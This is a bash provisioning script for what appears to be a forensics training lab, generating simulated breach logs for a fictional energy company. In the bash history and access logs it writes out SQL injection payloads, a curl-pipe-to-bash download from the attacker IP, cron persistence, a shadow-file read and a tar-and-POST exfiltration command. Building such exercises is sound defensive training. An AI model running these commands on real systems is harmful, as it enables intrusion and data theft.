#!/usr/bin/env bash
set -euo pipefail

# ─────────────────────────────────────────────────────────
# DEAD RECKONING II — Log Analysis & Incident Timeline
# Provision: generate AEGIS Energy breach log corpus
# ─────────────────────────────────────────────────────────

export DEBIAN_FRONTEND=noninteractive

echo "[*] Setting up directories..."
mkdir -p /evidence/logs /home/vagrant/workspace /home/vagrant/workspace/reports

# ─────────────────────────────────────────────────────────
# auth.log — SSH brute force + successful login + escalation
# ─────────────────────────────────────────────────────────
echo "[*] Generating auth.log..."
cat > /evidence/logs/auth.log << 'AUTHEOF'
May 29 01:55:04 aegis-web01 sshd[1200]: Server listening on 0.0.0.0 port 22.
May 29 02:00:11 aegis-web01 sshd[1244]: Invalid user admin from 203.0.113.12 port 41200
May 29 02:14:07 aegis-web01 sshd[1337]: Failed password for root from 185.220.101.47 port 43210 ssh2
May 29 02:14:09 aegis-web01 sshd[1337]: Failed password for root from 185.220.101.47 port 43211 ssh2
May 29 02:14:11 aegis-web01 sshd[1337]: Failed password for root from 185.220.101.47 port 43212 ssh2
May 29 02:14:13 aegis-web01 sshd[1337]: Failed password for root from 185.220.101.47 port 43213 ssh2
May 29 02:14:15 aegis-web01 sshd[1337]: Failed password for root from 185.220.101.47 port 43214 ssh2
May 29 02:15:03 aegis-web01 sshd[1352]: Failed password for invalid user oracle from 185.220.101.47 port 43880 ssh2
May 29 02:15:05 aegis-web01 sshd[1352]: Failed password for invalid user oracle from 185.220.101.47 port 43881 ssh2
May 29 02:16:44 aegis-web01 sshd[1401]: Failed password for www-data from 185.220.101.47 port 44100 ssh2
May 29 02:16:46 aegis-web01 sshd[1401]: Failed password for www-data from 185.220.101.47 port 44101 ssh2
May 29 02:16:48 aegis-web01 sshd[1401]: Failed password for www-data from 185.220.101.47 port 44102 ssh2
May 29 02:17:11 aegis-web01 sshd[1401]: Failed password for www-data from 185.220.101.47 port 44103 ssh2
May 29 02:22:30 aegis-web01 sshd[1502]: Failed password for www-data from 185.220.101.47 port 45000 ssh2
May 29 02:22:32 aegis-web01 sshd[1502]: Failed password for www-data from 185.220.101.47 port 45001 ssh2
May 29 02:34:18 aegis-web01 sshd[1678]: Failed password for www-data from 185.220.101.47 port 46710 ssh2
May 29 02:34:20 aegis-web01 sshd[1678]: Failed password for www-data from 185.220.101.47 port 46711 ssh2
May 29 02:45:01 aegis-web01 sshd[1820]: Failed password for www-data from 185.220.101.47 port 48200 ssh2
May 29 02:47:22 aegis-web01 sshd[2891]: Accepted password for www-data from 185.220.101.47 port 52144 ssh2
May 29 02:47:22 aegis-web01 sshd[2891]: pam_unix(sshd:session): session opened for user www-data by (uid=0)
May 29 02:47:22 aegis-web01 systemd-logind[812]: New session 14 of user www-data.
May 29 02:49:15 aegis-web01 sudo[2944]:  www-data : TTY=pts/0 ; PWD=/var/www/html ; USER=root ; COMMAND=/usr/bin/python3 -c import os; os.system("/bin/bash")
May 29 02:49:15 aegis-web01 sudo[2944]: pam_unix(sudo:session): session opened for user root by www-data(uid=33)
May 29 02:49:16 aegis-web01 su[2971]: Successful su for root by root
May 29 02:53:41 aegis-web01 cron[3001]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
May 29 03:00:01 aegis-web01 cron[3100]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
May 29 03:01:19 aegis-web01 CRON[3104]: (root) CMD (curl -s http://185.220.101.47/update.sh | bash)
May 29 03:07:02 aegis-web01 cron[3200]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
May 29 03:14:01 aegis-web01 cron[3301]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
May 29 03:22:07 aegis-web01 sshd[2891]: pam_unix(sshd:session): session closed for user www-data
May 29 04:00:01 aegis-web01 cron[3800]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
May 29 06:14:11 aegis-web01 sshd[4001]: Invalid user admin from 192.168.1.1 port 22334
May 29 08:00:01 aegis-web01 cron[5100]: (root) CMD (/tmp/.sysupd -q 2>/dev/null)
AUTHEOF

# ─────────────────────────────────────────────────────────
# apache2/access.log — normal traffic + attack sequence
# ─────────────────────────────────────────────────────────
echo "[*] Generating apache2/access.log..."
mkdir -p /evidence/logs/apache2
cat > /evidence/logs/apache2/access.log << 'APACHEEOF'
10.10.1.15 - - [29/May/2026:01:55:22 +0000] "GET / HTTP/1.1" 200 1543 "-" "Mozilla/5.0 (X11; Ubuntu; Linux x86_64) AppleWebKit/537.36"
10.10.1.15 - - [29/May/2026:01:55:23 +0000] "GET /static/main.css HTTP/1.1" 200 4421 "http://aegis-web01/" "Mozilla/5.0"
10.10.1.22 - - [29/May/2026:02:01:15 +0000] "GET /api/status HTTP/1.1" 200 89 "-" "curl/7.81.0"
10.10.1.22 - - [29/May/2026:02:01:17 +0000] "GET /api/telemetry HTTP/1.1" 200 1824 "-" "curl/7.81.0"
10.10.1.15 - - [29/May/2026:02:10:44 +0000] "GET /dashboard HTTP/1.1" 302 0 "-" "Mozilla/5.0"
10.10.1.15 - - [29/May/2026:02:10:44 +0000] "GET /login HTTP/1.1" 200 3201 "-" "Mozilla/5.0"
185.220.101.47 - - [29/May/2026:02:48:31 +0000] "GET / HTTP/1.1" 200 1543 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:33 +0000] "GET /robots.txt HTTP/1.1" 404 462 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:35 +0000] "GET /.htaccess HTTP/1.1" 403 491 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:37 +0000] "GET /server-status HTTP/1.1" 403 491 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:39 +0000] "GET /admin HTTP/1.1" 404 462 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:41 +0000] "GET /backup HTTP/1.1" 404 462 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:02:48:43 +0000] "GET /config.php HTTP/1.1" 404 462 "-" "Mozilla/5.0 (compatible; Nikto/2.1.6)"
185.220.101.47 - - [29/May/2026:03:14:55 +0000] "GET /api/grid-readings?sector=1'+OR+1=1--+- HTTP/1.1" 200 45821 "-" "python-requests/2.31.0"
185.220.101.47 - - [29/May/2026:03:15:01 +0000] "GET /api/grid-readings?sector=1'+UNION+SELECT+table_name,2,3+FROM+information_schema.tables--+- HTTP/1.1" 200 12034 "-" "python-requests/2.31.0"
185.220.101.47 - - [29/May/2026:03:15:07 +0000] "GET /api/grid-readings?sector=1'+UNION+SELECT+username,password,3+FROM+staff_credentials--+- HTTP/1.1" 200 8841 "-" "python-requests/2.31.0"
185.220.101.47 - - [29/May/2026:03:16:42 +0000] "GET /api/grid-readings?sector=1'+UNION+SELECT+load_file('/etc/passwd'),2,3--+- HTTP/1.1" 200 3211 "-" "python-requests/2.31.0"
185.220.101.47 - - [29/May/2026:03:17:22 +0000] "POST /api/report/export HTTP/1.1" 200 3276800 "-" "python-requests/2.31.0"
10.10.1.15 - - [29/May/2026:04:55:01 +0000] "GET / HTTP/1.1" 200 1543 "-" "Mozilla/5.0"
10.10.1.22 - - [29/May/2026:05:00:11 +0000] "GET /api/status HTTP/1.1" 200 89 "-" "curl/7.81.0"
APACHEEOF

# ─────────────────────────────────────────────────────────
# connections.log — simulated egress connections
# ─────────────────────────────────────────────────────────
echo "[*] Generating connections.log..."
cat > /evidence/logs/connections.log << 'CONNEOF'
# AEGIS Energy — Egress Connection Log (aegis-web01)
# Source: kernel netfilter conntrack export
# Period: 2026-05-29 00:00–08:00 UTC

TIMESTAMP                  DIRECTION  SRC_IP          SRC_PORT  DST_IP           DST_PORT  PROTO  BYTES      STATE
2026-05-29T01:30:14Z       EGRESS     10.0.10.50      54320     8.8.8.8          53        UDP    72         COMPLETE
2026-05-29T01:55:01Z       EGRESS     10.0.10.50      60012     151.101.2.133    443       TCP    4821       ESTABLISHED
2026-05-29T02:00:00Z       EGRESS     10.0.10.50      60100     91.189.91.83     443       TCP    9340       ESTABLISHED
2026-05-29T02:47:55Z       EGRESS     10.0.10.50      61001     185.220.101.47   8443      TCP    3276800    ESTABLISHED
2026-05-29T03:01:22Z       EGRESS     10.0.10.50      61100     185.220.101.47   80        TCP    3921       ESTABLISHED
2026-05-29T03:01:25Z       EGRESS     10.0.10.50      61101     185.220.101.47   8443      TCP    18441000   ESTABLISHED
2026-05-29T04:00:01Z       EGRESS     10.0.10.50      62000     185.220.101.47   8443      TCP    1024       ESTABLISHED
2026-05-29T05:30:01Z       EGRESS     10.0.10.50      62100     8.8.8.8          53        UDP    72         COMPLETE
2026-05-29T07:00:01Z       EGRESS     10.0.10.50      62200     91.189.91.83     80        TCP    4210       ESTABLISHED
CONNEOF

# ─────────────────────────────────────────────────────────
# crontab.bak — recovered attacker-modified crontab
# ─────────────────────────────────────────────────────────
echo "[*] Generating crontab.bak..."
cat > /evidence/logs/crontab.bak << 'CRONEOF'
# /var/spool/cron/crontabs/root — recovered backup
# Last modified: 2026-05-29 02:53:38 UTC
#
# m h  dom mon dow   command
17 *    * * *   root  cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
# === ADDED BY ATTACKER 2026-05-29 02:53:38 ===
* * * * *       root  /tmp/.sysupd -q 2>/dev/null
CRONEOF

# ─────────────────────────────────────────────────────────
# bash_history.recovered — root's bash history from the session
# ─────────────────────────────────────────────────────────
echo "[*] Generating bash_history.recovered..."
cat > /evidence/logs/bash_history.recovered << 'HISTEOF'
# Recovered from /root/.bash_history — session 2026-05-29
id
whoami
uname -a
cat /etc/passwd
cat /etc/shadow
ls /var/www/html/
cat /var/www/html/.env
curl -s http://185.220.101.47/stage2.sh -o /tmp/.sysupd
chmod +x /tmp/.sysupd
/tmp/.sysupd -q &
(crontab -l 2>/dev/null; echo "* * * * * root /tmp/.sysupd -q 2>/dev/null") | crontab -
curl http://185.220.101.47/update.sh | bash
mysqldump -u aegis_app -pH34lthDB2026 aegis_grid > /tmp/aegis_grid_full.sql
tar czf /tmp/exfil_pack.tar.gz /tmp/aegis_grid_full.sql /etc/passwd /etc/shadow /var/www/html/.env
curl -X POST -F "data=@/tmp/exfil_pack.tar.gz" http://185.220.101.47:8443/collect
rm -rf /tmp/aegis_grid_full.sql /tmp/exfil_pack.tar.gz
history -c
HISTEOF

# ─────────────────────────────────────────────────────────
# Set up workspace
# ─────────────────────────────────────────────────────────
cat > /home/vagrant/workspace/README.txt << 'WORKEOF'
DEAD RECKONING II — Evidence Log Corpus
=========================================
/evidence/logs/
  auth.log                 — SSH authentication log
  apache2/access.log       — Web server access log
  connections.log          — Egress connection log
  crontab.bak              — Recovered cron table
  bash_history.recovered   — Root bash history from attacker session

Your task: reconstruct the complete attack timeline and answer the five flags.
Build your timeline in /home/vagrant/workspace/reports/timeline.md
WORKEOF

chown -R vagrant:vagrant /home/vagrant/workspace/
chmod -R 644 /evidence/logs/
chmod 755 /evidence/logs/ /evidence/logs/apache2/

echo "[+] DEAD RECKONING II provision complete."
echo "[+] Log corpus: /evidence/logs/"
ls -la /evidence/logs/
